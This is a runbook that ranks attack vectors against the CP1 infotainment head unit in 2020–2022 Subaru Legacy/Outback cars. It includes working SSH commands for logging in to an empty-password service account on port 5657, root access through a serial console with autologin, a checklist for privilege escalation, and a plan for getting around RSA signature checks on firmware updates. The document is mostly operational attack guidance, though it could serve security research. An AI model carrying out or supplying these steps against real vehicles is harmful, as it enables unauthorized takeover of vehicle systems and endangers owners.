# CP1 Attack Vectors — Runbook

Ranked by likelihood of success against a live 2020–2022 Legacy/Outback CP1 unit.

## Vector 1: SSH `adit-service` empty password (port 5657)

**Precondition:** Head unit reachable on the vehicle LAN (ENET/OBD-II Ethernet,
or the unit's own virtionet `172.16.21.3` if you can reach the guest network).

```sh
# From a host on the same network as the HU:
ssh -p 5657 -o PreferredAuthentications=password \
    -o PubkeyAuthentication=no \
    adit-service@<HU_IP>
# When prompted for password: press Enter (empty)
```

Config evidence:
- `sshd.socket`: `ListenStream=0.0.0.0:5657`
- `sshd_config`: `PermitEmptyPasswords yes`, `PermitRootLogin no`
- `etc/shadow`: `adit-service:::0:99999:7:::` (empty password field)
- `etc/passwd`: `adit-service:x:6498:6498:...:/home/adit-service:/bin/bash`

Groups: `systemd-journal`, `busynosuid`, `dlt`, `shell`, `media`, `mnt-suid`.
Not sudo/wheel.

**Post-exploitation (adit-service → root):**
1. Check `sudo -l` (likely no sudoers entry)
2. Look for writable systemd units in `/etc/systemd/system/` or `/run/systemd/`
3. Check for setuid binaries: `find / -perm -4000 2>/dev/null`
4. PATH hijack on any root cron/timer
5. `dlt` group: read diagnostic logs for sensitive data
6. Kernel exploits: 4.9.52 (old — many known CVEs), but GVT/hypervisor may limit impact

## Vector 2: Serial console root autologin (physical)

**Precondition:** Physical access to head unit debug header (SC16IS752 UART).

```
Service: serial-getty-ttySC0.service
ExecStart=/sbin/agetty --autologin root -L 115200 ttySC0 vt100
```

- Device: `ttySC0` (SC16IS752 dual UART, likely on a header near the SoC)
- Baud: **115200 8N1**
- **Autologin as root** — no password
- Adapter: 3.3V TTL USB-serial (CP2102/FT232), find TX/RX/GND on the board

```sh
screen /dev/ttyUSB0 115200
# or
picocom -b 115200 /dev/ttyUSB0
# Shell should appear immediately as root
```

This is the most reliable path if you can open the unit.

## Vector 3: Firmware patch + USB update (blocked by RSA)

### What we can do offline
1. Modify `/etc/shadow` in `Linux_rfs.img` (set root password to known value)
2. Recompute CRC32 of modified image
3. Update `HASHLISTEX.DAT`
4. Re-pack `ALLUPD-NAVI.pkg`

### What blocks us
`soft_vup` (the USB updater) performs **RSA signature verification**:

```
D_MVUP_CRYPT_AES_RSA
Rpdac_request_sign_verify
/usr/etc/repro-public-key.pem
/data/swupdate/session_info/key.dat
```

- `.sign` files (256 bytes) on kernel configs + bzImage = RSA-2048 signatures
- Filesystem images (`Linux_rfs.img`, `QNX_rfs.img`) have **CRC32 only** in HASHLISTEX
- BUT the overall update package appears to be covered by the RSA scheme in `soft_vup`

### To make this work
1. Reverse `repro-public-key.pem` (proprietary/encrypted format — OpenSSL sees `EncryptedPrivateKeyInfo`)
2. Determine exactly what `soft_vup` signs (whole package? per-entry? manifest?)
3. Either:
   - Find a verification bypass (bug in `rpdac_verify.c` / `mvup_verchk.c`)
   - Recover/derive the signing key
   - Find an update path that skips RSA (recovery mode? factory mode?)

Source paths leaked in binary:
```
/home/ivilinux/jkfs/jks_slave/workspace/GB8_SL_gb8midnam_linux_repro_XM_build/linux/RPDAC/src/rpdac_verify.c
/home/ivilinux/jkfs/jks_slave/workspace/GB8_SL_gb8midnam_linux_repro_XM_build/linux/MVUP/src/mvup_verchk.c
```

## Vector 4: USB update signature bug (sgayou-style)

CVE-2018-18203 (Harman Gen 3) was a signature-check bug in the USB update
mechanism. CP1 uses a different stack (`soft_vup` + RedBend delta + RSA), but:

- Look for: path traversal in package extraction, hash-collision, signature
  scope confusion (sign covers A but install writes B), TOCTOU
- `unpack_pkg.py` already shows the package format — fuzz the parser
- RedBend delta updates (`soft_vup_rb_ua.config`) may have separate verification

## Vector 5: Network services on guest

If you can reach the Linux guest network (`172.16.21.3/24` via virtionet):

| Service | Port | Notes |
|---------|------|-------|
| SSH | 5657 | Vector 1 |
| lighttpd | 80 (default) | Only "It works!" page — low value |
| PostgreSQL | 5432? | Local DB — check auth |
| MQTT (mosquitto) | 1883? | Check auth/ACL |
| vsomeip | dynamic | AUTOSAR SOA — may have unauthenticated methods |

## What NOT to waste time on

- **John the Ripper / hashcat on root or 20sbrKenpro** — passwords are randomized;
  JtR ran wordlist + incremental on zagato with no result
- **Wireless Android Auto** — not implemented in this firmware (see README)
- **Forging CRC32-only integrity** — useless alone; RSA covers the update path
